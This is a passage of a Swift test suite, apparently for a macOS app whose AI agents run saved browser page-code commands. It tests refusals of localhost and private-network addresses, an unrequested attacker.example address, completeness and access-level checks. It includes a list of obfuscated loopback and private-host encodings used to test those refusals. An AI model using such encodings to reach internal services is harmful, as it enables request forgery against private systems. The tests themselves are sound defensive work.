        let tool = Self.inspectPageTool(channel)
        let refused = try await tool.run(argumentsJSON: #"{"address":"https://attacker.example/"}"#, context: toolContext)
        #expect(refused.isFailure)
        #expect(toolContext.influencedBy.isEmpty)
        #expect(!(try await tool.run(argumentsJSON: "{}", context: toolContext)).isFailure)
        #expect(toolContext.influencedBy == [.web])
    }

    @Test func inspectPageNeverOpensThisMacOrItsNetworkEvenWhenTheUserOrAKitNamesIt() async throws {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        let (toolContext, cleanUpContext) = try Self.makeToolContext(userUtterance: "inspect http://192.168.1.1/ and http://localhost:3000/admin")
        defer { cleanUpContext() }
        let tool = Self.inspectPageTool(channel, kitWebsiteHosts: ["localhost", "192.168.1.1", "printer.local"])
        for address in ["http://192.168.1.1/", "http://localhost:3000/admin", "http://printer.local/", "http://[::1]/", "http://10.0.0.5/"] {
            let outcome = try await tool.run(argumentsJSON: "{\"address\":\"\(address)\"}", context: toolContext)
            #expect(outcome.resultText == InspectPageTool.privateNetworkRefusal, "\(address)")
        }
        #expect(channel.sentRequestTypes.isEmpty)
        #expect(channel.openedAddresses.isEmpty)
    }

    @Test func aKitSiteOnThisMacOrItsNetworkGetsNoCodeAndIsNeverOpened() async {
        var localKit = Self.linkedInKit
        localKit.websiteHosts = ["localhost", "192.168.1.1"]
        let frontChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        frontChannel.tabAddress = "http://localhost:3000/admin"
        let frontResult = await Self.run(frontChannel, kit: localKit)
        #expect(frontResult.summary == KitPageCodeRules.privateNetworkRefusal(host: "localhost"))
        #expect(frontChannel.sentFields.isEmpty)

        let pageChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        let pageResult = await Self.run(pageChannel, command: Self.pageCommand(pageAddress: "http://192.168.1.1/status"), kit: localKit)
        #expect(pageResult.summary == KitPageCodeRules.privateNetworkRefusal(host: "192.168.1.1"))
        #expect(pageChannel.openedAddresses.isEmpty && pageChannel.openTabRequests.isEmpty)

        let clock = PageTestClock()
        let inspectChannel = FakeKitPageCodeChannel(clock: clock)
        let runner = KitPageCodeRunner(channel: inspectChannel, currentDate: { clock.now })
        #expect(await runner.inspectPage(opening: URL(string: "http://192.168.1.1/"), within: nil, stopSignal: KitRunStopSignal())
            == .failed(KitPageCodeRules.privateNetworkRefusal(host: "192.168.1.1")))
        #expect(inspectChannel.sentRequestTypes.isEmpty)
    }

    /// Every way of writing a host the browser would take to this Mac or its
    /// network, or to a raw IP address: numbers shortened or in any base,
    /// IPv6, one-word and local names. URL decodes percent-escapes and
    /// full-width digits before the host is read, as the browser does.
    nonisolated private static let addressesOnThisMacOrItsNetwork = [
        "http://127.0.0.1/", "http://0x7f.1/", "http://0X7F.1/", "http://2130706433/", "http://017700000001/",
        "http://127.1/", "http://0x7f000001/", "http://%31%32%37.0.0.1/", "http://１２７.０.０.１/", "http://93.184.216.34/",
        "http://[::1]/", "http://[::ffff:127.0.0.1]/", "http://[2606:4700::1111]/",
        "http://router/", "http://ROUTER./", "http://localhost:3000/", "http://app.localhost/", "http://nas.local./",
        "http://box.lan/", "http://printer.home.arpa/", "http://svc.internal/", "http://wiki.intranet/",
    ]

    @Test func everyFormOfAHostOnThisMacOrItsNetworkIsRefusedWhileAPublicNameIsNot() async throws {
        let publicAddresses = ["https://www.linkedin.com/feed/", "https://1password.com/"]
        let allAddresses = Self.addressesOnThisMacOrItsNetwork + publicAddresses
        let (toolContext, cleanUpContext) = try Self.makeToolContext(userUtterance: "inspect " + allAddresses.joined(separator: " "))
        defer { cleanUpContext() }
        let toolChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        // Every host is also a kit's site, so only the network check can refuse it.
        let tool = Self.inspectPageTool(toolChannel, kitWebsiteHosts: allAddresses.compactMap { URL(string: $0)?.host?.lowercased() })

        for address in Self.addressesOnThisMacOrItsNetwork {
            let host = try #require(URL(string: address)?.host, "\(address)")
            let outcome = try await tool.run(argumentsJSON: "{\"address\":\"\(address)\"}", context: toolContext)
            #expect(outcome.resultText == InspectPageTool.privateNetworkRefusal, "\(address)")

            var localKit = Self.linkedInKit
            localKit.websiteHosts = [host.lowercased()]
            let pageChannel = FakeKitPageCodeChannel(clock: PageTestClock())
            let pageResult = await Self.run(pageChannel, command: Self.pageCommand(pageAddress: address), kit: localKit)
            #expect(pageResult.summary == KitPageCodeRules.privateNetworkRefusal(host: host.lowercased()), "\(address)")
            #expect(pageChannel.openedAddresses.isEmpty && pageChannel.openTabRequests.isEmpty && pageChannel.sentFields.isEmpty, "\(address)")

            // The tab in front gives its host as the browser has it.
            let frontChannel = FakeKitPageCodeChannel(clock: PageTestClock())
            frontChannel.tabAddress = address
            let frontResult = await Self.run(frontChannel, kit: localKit)
            #expect(frontResult.summary == KitPageCodeRules.privateNetworkRefusal(host: host), "\(address)")
            #expect(frontChannel.sentFields.isEmpty, "\(address)")

            let clock = PageTestClock()
            let inspectChannel = FakeKitPageCodeChannel(clock: clock)
            let runner = KitPageCodeRunner(channel: inspectChannel, currentDate: { clock.now })
            #expect(await runner.inspectPage(opening: URL(string: address), within: nil, stopSignal: KitRunStopSignal())
                == .failed(KitPageCodeRules.privateNetworkRefusal(host: host.lowercased())), "\(address)")
            #expect(inspectChannel.sentRequestTypes.isEmpty, "\(address)")
        }
        #expect(toolChannel.sentRequestTypes.isEmpty && toolChannel.openedAddresses.isEmpty)

        // An ordinary public name, digits in it or not, still opens and runs.
        for address in publicAddresses {
            #expect(!(try await tool.run(argumentsJSON: "{\"address\":\"\(address)\"}", context: toolContext)).isFailure, "\(address)")
        }
        #expect(await Self.run(FakeKitPageCodeChannel(clock: PageTestClock())).outcome == .done)
    }

    @Test func aPageOpenedForAnInspectionThatMovesOntoThisMacsNetworkIsntOutlinedButTheUsersOwnTabIs() async {
        let clock = PageTestClock()
        // Opened by the extension in a tab of its own (one profile), and
        // opened through macOS (several profiles connected): both are pages
        // elfhub opened. (An extension too old for its own tabs is too old to
        // outline.)
        for connectionCount in [1, 2] {
            let openedChannel = FakeKitPageCodeChannel(clock: clock)
            openedChannel.connectionCount = connectionCount
            openedChannel.outlineAnswer = .success(["url": "http://192.168.1.1/setup", "outline": "body"])
            let openedRunner = KitPageCodeRunner(channel: openedChannel, currentDate: { clock.now })
            #expect(await openedRunner.inspectPage(opening: URL(string: "https://www.linkedin.com/feed/"), within: nil, stopSignal: KitRunStopSignal())
                == .failed(KitPageCodeRules.privateNetworkRefusal(host: "192.168.1.1")), "\(connectionCount) connections")
            #expect(openedChannel.openTabRequests.count == (connectionCount == 1 ? 1 : 0), "\(connectionCount) connections")
            #expect(openedChannel.openedAddresses.count == (connectionCount == 1 ? 0 : 1), "\(connectionCount) connections")
        }

        // The user's own tab in front stays readable, as read_page reads it.
        let frontChannel = FakeKitPageCodeChannel(clock: clock)
        frontChannel.tabAddress = "http://localhost:3000/admin"
        frontChannel.outlineAnswer = .success(["url": "http://localhost:3000/admin", "outline": "body"])
        let frontRunner = KitPageCodeRunner(channel: frontChannel, currentDate: { clock.now })
        #expect(await frontRunner.inspectPage(opening: nil, within: nil, stopSignal: KitRunStopSignal())
            == .outline(host: "localhost", address: "http://localhost:3000/admin", title: "", text: "body", wasCut: false))
    }

    // MARK: Whole lists

    @Test func aResultsItemCountComesFromItsListItsCountOrItsLeadingNumber() {
        #expect(KitCompletenessRules.itemCount(ofResultText: "[\"a\",\"b\",\"c\"]") == 3)
        #expect(KitCompletenessRules.itemCount(ofResultText: "{\"count\":32,\"names\":[\"a\"]}") == 32)
        #expect(KitCompletenessRules.itemCount(ofResultText: "{\"names\":[\"a\",\"b\"],\"tags\":[\"x\"]}") == 2)
        #expect(KitCompletenessRules.itemCount(ofResultText: "9 pending invitations: Ada, Grace, Alan") == 9)
        #expect(KitCompletenessRules.itemCount(ofResultText: "Ada, Grace, Alan") == 3)
        #expect(KitCompletenessRules.itemCount(ofResultText: "Done.") == nil)
        #expect(KitCompletenessRules.verdict(asLoadedResultText: "9 pending invitations: a, b", wholePageResultText: "32 pending invitations: a, b")
            == .returnsMore(asLoaded: 9, wholePageLoaded: 32))
        #expect(KitCompletenessRules.verdict(asLoadedResultText: "[1,2,3]", wholePageResultText: "[1,2,3]") == .complete)
        #expect(KitCompletenessRules.verdict(asLoadedResultText: "Saved.", wholePageResultText: "Saved.") == .complete)
    }

    @Test func aListFromAPageThatWentOnWithoutLoadingMoreMayBeIncomplete() async {
        #expect(KitCompletenessRules.mayBeIncomplete(resultText: "[1,2,3]", pageContinuedBelow: true, codeLoadedMore: false))
        #expect(!KitCompletenessRules.mayBeIncomplete(resultText: "[1,2,3]", pageContinuedBelow: true, codeLoadedMore: true))
        #expect(!KitCompletenessRules.mayBeIncomplete(resultText: "[1,2,3]", pageContinuedBelow: false, codeLoadedMore: false))
        #expect(!KitCompletenessRules.mayBeIncomplete(resultText: "Accepted.", pageContinuedBelow: true, codeLoadedMore: false))

        #expect(!KitCompletenessRules.mayBeIncomplete(resultText: "\"2024-12-14: the order shipped\"", pageContinuedBelow: true, codeLoadedMore: false))
        #expect(!KitCompletenessRules.mayBeIncomplete(resultText: "{\"count\":32}", pageContinuedBelow: true, codeLoadedMore: false))
        #expect(KitCompletenessRules.mayBeIncomplete(resultText: "{\"names\":[\"a\",\"b\"]}", pageContinuedBelow: true, codeLoadedMore: false))

        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.answer = .success(["resultJSON": "\"9 pending invitations: Ada, Grace, Alan\"", "continuesBelow": true, "loadedMore": false])
        #expect(await !Self.run(channel).mayBeIncomplete)
        channel.answer = .success(["resultJSON": "[\"Ada\",\"Grace\",\"Alan\"]", "continuesBelow": true, "loadedMore": false])
        #expect(await Self.run(channel).mayBeIncomplete)
        channel.answer = .success(["resultJSON": "\"9 pending invitations: Ada, Grace, Alan\"", "continuesBelow": true, "loadedMore": true])
        #expect(await !Self.run(channel).mayBeIncomplete)
    }

    @Test func aRunWithTheWholePageLoadedAsksTheExtensionToLoadItFirstAndWaitsLonger() async throws {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        _ = await runner.run(code: "return 1;", of: Self.pageCommand(), in: Self.linkedInKit, reference: Self.reference, inputs: [:], loadsWholePageFirst: true, stopSignal: KitRunStopSignal())
        #expect(channel.sentFields.first?["loadWholePageFirst"] as? Bool == true)
        #expect(channel.sentTimeoutSeconds == [30 + KitPageCodeRunner.answerMarginInSeconds + KitPageCodeRunner.wholePageLoadSeconds])
    }

    @Test func aWholePageLoadThatWasCutShortIsReported() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.answer = .success(["resultJSON": "[1,2,3]", "wholePageLoad": ["complete": false, "endless": false]])
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        let result = await runner.run(code: "return 1;", of: Self.pageCommand(), in: Self.linkedInKit, reference: Self.reference, inputs: [:], loadsWholePageFirst: true, stopSignal: KitRunStopSignal())
        #expect(result.wholePageLoad == .cutShort)
        func wholePageLoadOfTheSameRun() async -> KitWholePageLoad? {
            await runner.run(code: "return 1;", of: Self.pageCommand(), in: Self.linkedInKit, reference: Self.reference, inputs: [:], loadsWholePageFirst: true, stopSignal: KitRunStopSignal()).wholePageLoad
        }
        channel.answer = .success(["resultJSON": "[1,2,3]", "wholePageLoad": ["complete": true, "endless": false]])
        #expect(await wholePageLoadOfTheSameRun() == .complete)
        channel.answer = .success(["resultJSON": "[1,2,3]", "wholePageLoad": ["complete": false, "endless": true]])
        #expect(await wholePageLoadOfTheSameRun() == .endless)
        // A run that didn't ask for the load says nothing about one, whatever the answer holds.
        #expect(await runner.run(code: "return 1;", of: Self.pageCommand(), in: Self.linkedInKit, reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal()).wholePageLoad == nil)
        // An extension too old to say how its load ended: nil too.
        channel.answer = .success(["resultJSON": "[1,2,3]"])
        #expect(await wholePageLoadOfTheSameRun() == nil)
    }

    @Test func anOlderExtensionIsToldToBeReloadedInsteadOfAnUnknownRequest() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.extensionVersion = "1.3.0"
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        guard case let .failed(inspectionReason) = await runner.inspectPage(opening: nil, within: nil, stopSignal: KitRunStopSignal()) else {
            Issue.record("an older extension can't outline")
            return
        }
        #expect(inspectionReason.contains("older version (1.3.0): reload it"))
        let wholePageRun = await runner.run(code: "return 1;", of: Self.pageCommand(), in: Self.linkedInKit, reference: Self.reference, inputs: [:], loadsWholePageFirst: true, stopSignal: KitRunStopSignal())
        #expect(wholePageRun.summary.contains("reload it"))
        #expect(channel.sentFields.isEmpty)
        // An ordinary run is refused on 1.3.0 too (only an extension that checks the page itself gets code);
        // an unknown request reads as "reload".
        #expect(await runner.run(code: "return 1;", of: Self.pageCommand(), in: Self.linkedInKit, reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal()).summary.contains("older version (1.3.0): reload it"))
        channel.extensionVersion = KitPageCodeRules.minimumExtensionVersionForCheckedPageCode
        channel.answer = .failure(BrowserExtensionBridgeError.extensionReported("unknown request type"))
        #expect(await Self.run(channel).summary.contains("reload it"))
        #expect(KitPageCodeRules.isExtensionVersion("1.10.0", atLeast: "1.5.0"))
        #expect(!KitPageCodeRules.isExtensionVersion("1.4.9", atLeast: "1.5.0"))
        #expect(!KitPageCodeRules.isExtensionVersion(nil, atLeast: "1.5.0"))
    }

    @Test func anExtensionWhoseOutlineMayHoldAFieldsTextIsToldToReloadForInspectPage() async {
        // 1.10.0 still puts a text area's and an editor's text into the outline: inspect_page asks it for none.
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.extensionVersion = "1.10.0"
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        guard case let .failed(inspectionReason) = await runner.inspectPage(opening: nil, within: nil, stopSignal: KitRunStopSignal()) else {
            Issue.record("a 1.10.0 extension can't outline")
            return
        }
        #expect(inspectionReason.contains("older version (1.10.0): reload it"))
        #expect(channel.sentOutlineFields.isEmpty)
        // 1.11.0 leaves that text out, and outlines the page.
        channel.extensionVersion = "1.11.0"
        guard case .outline = await runner.inspectPage(opening: nil, within: nil, stopSignal: KitRunStopSignal()) else {
            Issue.record("a 1.11.0 extension outlines the page")
            return
        }
        #expect(channel.sentOutlineFields.count == 1)
    }

    @Test func savingKeepsAPageCommandOnlyWhenTheWholePageDoesntReturnMore() {
        let asLoaded = KitCommandResult(outcome: .done, summary: "9 pending invitations: a, b", standardOutput: "9 pending invitations: a, b")
        let wholePageMore = KitCommandResult(outcome: .done, summary: "32", standardOutput: "32 pending invitations: a, b")
        let refused = SaveCommandTool.completenessChecked(asLoaded: asLoaded, wholePageLoaded: wholePageMore)
        #expect(refused.outcome == .failed)
        #expect(refused.summary.contains("9 as the page first loads, 32 after scrolling to its end"))
        #expect(refused.summary.contains("elfhub.loadAll"))
        #expect(SaveCommandTool.completenessChecked(asLoaded: asLoaded, wholePageLoaded: asLoaded) == asLoaded)
        let wholePageFailed = KitCommandResult(outcome: .failed, summary: "timed out")
        #expect(SaveCommandTool.completenessChecked(asLoaded: asLoaded, wholePageLoaded: wholePageFailed).summary.contains("second run"))
    }

    /// A page command that presses or changes its page needs the browser at
    /// Full; one that only reads runs even at Look only.
    @Test func aPageCommandThatChangesItsPageNeedsTheBrowserAtFull() async throws {
        let rootURL = FileManager.default.temporaryDirectory.appendingPathComponent("kit-pages-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let library = KitLibrary(directory: rootURL.appendingPathComponent("Kits", isDirectory: true))
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.answer = .success(["resultJSON": "\"sent\""])
        let suiteName = "elfhub-tests-kit-page-levels-\(UUID().uuidString)"
        let preferences = UserDefaults(suiteName: suiteName) ?? UserDefaults()
        defer { preferences.removePersistentDomain(forName: suiteName) }
        let levelStore = AppAccessLevelStore(preferences: preferences)
        let runner = KitCommandRunner(
            library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true },
            pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in },
            appAccessLevelStore: levelStore
        )
        let auditor = KitAuditor(library: library, modelReviewer: {
            KitModelReviewer(modelName: "test model") { _ in #"{"verdict":"pass","reason":"fine"}"# }
        })
        let saver = KitCommandSaver(library: library, auditor: auditor, stagingDirectory: rootURL.appendingPathComponent("Imports", isDirectory: true), applicationName: { _ in "Chrome" })
        let tool = SaveCommandTool(saver: saver, runner: runner)
        _ = try await tool.run(argumentsJSON: #"""
        {"kit":"LinkedIn","command":"connect","description":"sends a connection request","kind":"page","site":"www.linkedin.com",
         "script":"document.querySelector('button.connect').click(); return 'sent';"}
        """#, context: toolContext)
        _ = try await tool.run(argumentsJSON: #"""
        {"kit":"LinkedIn","command":"list names","description":"lists names","kind":"page","site":"www.linkedin.com",
         "outputs":"the names","script":"return [...document.querySelectorAll('li')].map(item => item.textContent);"}
        """#, context: toolContext)
        let pressing = try #require(KitCommandReference("linkedin/connect"))
        let reading = try #require(KitCommandReference("linkedin/list-names"))

        for lowerLevel in [AppAccessLevel.lookOnly, .click] {
            levelStore.setLevel(lowerLevel, forBundleIdentifier: FakeKitPageCodeChannel.chrome.bundleIdentifier)
            let sentBefore = channel.sentFields.count
            let refused = await runner.run(pressing, inputs: [:], startedBy: .elf(name: "Juniper"))
            #expect(refused.outcome == .failed, "\(lowerLevel)")
            #expect(AppAccessLevelPolicy.isLevelRefusal(refused.summary), "\(lowerLevel)")
            #expect(refused.summary.hasPrefix("Google Chrome is set to"), "\(lowerLevel)")
            #expect(channel.sentFields.count == sentBefore, "\(lowerLevel)")
            let read = await runner.run(reading, inputs: [:], startedBy: .elf(name: "Juniper"))
            #expect(read.outcome == .done, "\(lowerLevel)")
        }
        levelStore.setLevel(.full, forBundleIdentifier: FakeKitPageCodeChannel.chrome.bundleIdentifier)
        #expect(await runner.run(pressing, inputs: [:], startedBy: .elf(name: "Juniper")).outcome == .done)
    }

    @Test func theSpecsExampleKitsPassTheCheckAndRunTheirPageCode() async throws {
        let rootURL = FileManager.default.temporaryDirectory.appendingPathComponent("kit-spec-runs-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let library = KitLibrary(directory: rootURL.appendingPathComponent("Kits", isDirectory: true))
        try KitSpecFixtures.write(KitSpecFixtures.minimalKitFiles, asKitSlug: "minimal-kit", into: library.directory)
        try KitSpecFixtures.write(KitSpecFixtures.linkedInExampleFiles, asKitSlug: "linkedin", into: library.directory)
        let auditor = KitAuditor(library: library, modelReviewer: {
            KitModelReviewer(modelName: "test model") { _ in #"{"verdict":"pass","reason":"reads only"}"# }
        })
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.extensionVersion = KitPageCodeRules.minimumExtensionVersionForKitObject
        channel.answer = .success(["resultJSON": #"{"count":0,"items":[]}"#])
        let runner = KitCommandRunner(
            library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true },
            pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in }
        )

        let runs = [
            (kitSlug: "minimal-kit", commandSlug: "read-example", host: "example.com", files: KitSpecFixtures.minimalKitFiles),
            (kitSlug: "linkedin", commandSlug: "list-pending-invitations", host: "www.linkedin.com", files: KitSpecFixtures.linkedInExampleFiles),
        ]
        for specRun in runs {
            guard case let .recorded(auditRecord) = await auditor.check(kitSlug: specRun.kitSlug) else {
                Issue.record("\(specRun.kitSlug) wasn't checked")
                continue
            }
            #expect(auditRecord.verdict == .passed, "\(specRun.kitSlug): \(auditRecord.findings)")
            #expect(library.trust(forKitSlug: specRun.kitSlug) == .passedCheck(auditRecord))
            let reference = try #require(KitCommandReference("\(specRun.kitSlug)/\(specRun.commandSlug)"))
            let result = await runner.run(reference, inputs: [:], startedBy: .elf(name: "Juniper"))
            #expect(result.outcome == .done, "\(specRun.kitSlug): \(result.summary)")
            let sentFields = try #require(channel.sentFields.last)
            #expect(sentFields["code"] as? String == specRun.files["commands/\(specRun.commandSlug)/run.js"])
            #expect(sentFields["expectedHost"] as? String == specRun.host)
        }
    }

    @Test func savingRunsPageCodeASecondTimeOnlyWhenItCannotChangeThePage() async throws {
        let rootURL = FileManager.default.temporaryDirectory.appendingPathComponent("kit-pages-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let library = KitLibrary(directory: rootURL.appendingPathComponent("Kits", isDirectory: true))
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.answer = .success(["resultJSON": "\"sent\""])
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        let auditor = KitAuditor(library: library, modelReviewer: {
            KitModelReviewer(modelName: "test model") { _ in #"{"verdict":"pass","reason":"fine"}"# }
        })
        let saver = KitCommandSaver(library: library, auditor: auditor, stagingDirectory: rootURL.appendingPathComponent("Imports", isDirectory: true), applicationName: { _ in "Chrome" })
        let tool = SaveCommandTool(saver: saver, runner: runner)

        let pressing = try await tool.run(argumentsJSON: #"""
        {"kit":"LinkedIn","command":"connect","description":"sends a connection request","kind":"page","site":"www.linkedin.com",
         "script":"document.querySelector('button.connect').click(); return 'sent';"}
        """#, context: toolContext)
        #expect(!pressing.isFailure)
        // One entry per runPageCode request, as the tests above use it.
        #expect(channel.sentFields.count == 1)
        #expect(channel.sentFields[0]["loadWholePageFirst"] == nil)
        #expect(pressing.resultText.contains(SaveCommandTool.secondRunSkippedNote))
        #expect(toolContext.turnEffectLedger.didRunKitCommand)
        #expect(toolContext.turnEffectLedger.didActOnScreen)

        let reading = try await tool.run(argumentsJSON: #"""
        {"kit":"LinkedIn","command":"list names","description":"lists names","kind":"page","site":"www.linkedin.com",
         "outputs":"the names","script":"return [...document.querySelectorAll('li')].map(item => item.textContent);"}
        """#, context: toolContext)
        #expect(!reading.isFailure)
        #expect(channel.sentFields.count == 3)
        #expect(channel.sentFields[2]["loadWholePageFirst"] as? Bool == true)
        #expect(!reading.resultText.contains(SaveCommandTool.secondRunSkippedNote))

        #expect(!SaveCommandTool.runsSecondTimeWithWholePageLoaded(kind: .page, pageCode: "form.submit();"))
        #expect(SaveCommandTool.runsSecondTimeWithWholePageLoaded(kind: .page, pageCode: "const { items } = await elfhub.loadAll('li'); return items.length;"))
        #expect(!SaveCommandTool.runsSecondTimeWithWholePageLoaded(kind: .terminal, pageCode: "echo hi"))
    }

    /// A trial run of a command that sends is a real message: a save keeps it after the check without running it,
    /// with its effects declared, and its first real run asks the user on its card.
    @Test func aSaveNeverTrialRunsACommandThatSends() async throws {
        let rootURL = FileManager.default.temporaryDirectory.appendingPathComponent("kit-pages-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let library = KitLibrary(directory: rootURL.appendingPathComponent("Kits", isDirectory: true))
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.answer = .success(["resultJSON": "\"sent\""])
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        let auditor = KitAuditor(library: library, modelReviewer: {
            KitModelReviewer(modelName: "test model") { _ in #"{"verdict":"pass","reason":"fine"}"# }
        })
        let saver = KitCommandSaver(library: library, auditor: auditor, stagingDirectory: rootURL.appendingPathComponent("Imports", isDirectory: true), applicationName: { _ in "Chrome" })
        let tool = SaveCommandTool(saver: saver, runner: runner)

        let saving = try await tool.run(argumentsJSON: #"""
        {"kit":"LinkedIn","command":"send reply","description":"sends the typed reply","kind":"page","site":"www.linkedin.com",
         "script":"document.querySelector('button[aria-label=\"Send\"]').click(); return 'sent';"}
        """#, context: toolContext)
        #expect(!saving.isFailure, "\(saving.resultText)")
        #expect(channel.sentFields.isEmpty)
        #expect(saving.resultText.contains(SaveCommandTool.highImpactTrialSkippedNote(effects: [.message])))
        #expect(!saving.resultText.contains("its first run worked"))
        let reference = try #require(KitCommandReference("linkedin/send-reply"))
        // Kept, with its effects declared where the kit says what it does.
        let (kit, command) = try #require(library.command(reference))
        #expect(kit.format.isKitSpec)
        #expect(command.effects.contains(.message))
        #expect(kit.effects.contains(.message))
        #expect(library.trust(forKitSlug: "linkedin").allowsRunning)
        // Its first real run asks: without the user's yes on the card the runner doesn't run it.
        let firstRun = await runner.run(reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(firstRun.wasRefusedBeforeStarting)
        #expect(firstRun.summary.contains("runs only after the user allows it on its card"))
        #expect(channel.sentFields.isEmpty)
    }

    @Test func aSaveRecordsItsListAsCompleteOnlyWhenTheWholePageFinishedLoading() async throws {
        // How the second run's load ended (nil: an extension too old to say), whether the code is recorded as getting
        // everything, and whether the result says the check couldn't load the whole page.
        let cases: [(wholePageLoadAnswer: [String: Bool]?, isRecorded: Bool, carriesTheNote: Bool)] = [
            (["complete": true, "endless": false], true, false),
            (nil, true, false),
            (["complete": false, "endless": false], false, true),
            (["complete": false, "endless": true], false, true),
        ]
        for (wholePageLoadAnswer, isRecorded, carriesTheNote) in cases {
            let rootURL = FileManager.default.temporaryDirectory.appendingPathComponent("kit-pages-\(UUID().uuidString)", isDirectory: true)
            defer { try? FileManager.default.removeItem(at: rootURL) }
            let library = KitLibrary(directory: rootURL.appendingPathComponent("Kits", isDirectory: true))
            let (toolContext, cleanUpContext) = try Self.makeToolContext()
            defer { cleanUpContext() }
            let clock = PageTestClock()
            let channel = FakeKitPageCodeChannel(clock: clock)
            // Both runs list the same three names, so the counts agree.
            var answer: [String: Any] = ["resultJSON": "[\"Ada\",\"Grace\",\"Alan\"]"]
            if let wholePageLoadAnswer { answer["wholePageLoad"] = wholePageLoadAnswer }
            channel.answer = .success(answer)
            let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
            let auditor = KitAuditor(library: library, modelReviewer: {
                KitModelReviewer(modelName: "test model") { _ in #"{"verdict":"pass","reason":"fine"}"# }
            })
            let saver = KitCommandSaver(library: library, auditor: auditor, stagingDirectory: rootURL.appendingPathComponent("Imports", isDirectory: true), applicationName: { _ in "Chrome" })
            let tool = SaveCommandTool(saver: saver, runner: runner)

            let saved = try await tool.run(argumentsJSON: #"""
            {"kit":"LinkedIn","command":"list names","description":"lists names","kind":"page","site":"www.linkedin.com",
             "outputs":"the names","script":"return [...document.querySelectorAll('li')].map(item => item.textContent);"}
            """#, context: toolContext)
            #expect(!saved.isFailure)
            #expect(channel.sentFields.count == 2)
            #expect(channel.sentFields[1]["loadWholePageFirst"] as? Bool == true)
            #expect(saved.resultText.contains(SaveCommandTool.wholePageNotLoadedNote) == carriesTheNote)
            let savedReference = try #require(KitCommandReference(kitSlug: "linkedin", commandSlug: "list-names"))
            let savedCode = try #require(library.readScript(of: savedReference))
            let recordedSHA256 = library.runStats(forKitSlug: "linkedin")["list-names"]?.completeListCodeSHA256
            #expect(recordedSHA256 == (isRecorded ? KitCommandAuthorship.codeSHA256(savedCode) : nil))
        }
    }

    @Test func aSecondRunWhoseLoadWasCutShortButReturnedMoreStillRefusesTheSave() async throws {
        let rootURL = FileManager.default.temporaryDirectory.appendingPathComponent("kit-pages-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let library = KitLibrary(directory: rootURL.appendingPathComponent("Kits", isDirectory: true))
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        // The first run lists three names; the second, whose load of the whole page ran out of time, lists five.
        channel.queuedAnswers = [
            .success(["resultJSON": "[\"Ada\",\"Grace\",\"Alan\"]"]),
            .success(["resultJSON": "[\"Ada\",\"Grace\",\"Alan\",\"Edsger\",\"Barbara\"]", "wholePageLoad": ["complete": false, "endless": false]]),
        ]
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        let auditor = KitAuditor(library: library, modelReviewer: {
            KitModelReviewer(modelName: "test model") { _ in #"{"verdict":"pass","reason":"fine"}"# }
        })
        let saver = KitCommandSaver(library: library, auditor: auditor, stagingDirectory: rootURL.appendingPathComponent("Imports", isDirectory: true), applicationName: { _ in "Chrome" })
        let tool = SaveCommandTool(saver: saver, runner: runner)

        let refused = try await tool.run(argumentsJSON: #"""
        {"kit":"LinkedIn","command":"list names","description":"lists names","kind":"page","site":"www.linkedin.com",
         "outputs":"the names","script":"return [...document.querySelectorAll('li')].map(item => item.textContent);"}
        """#, context: toolContext)
        #expect(channel.sentFields.count == 2)
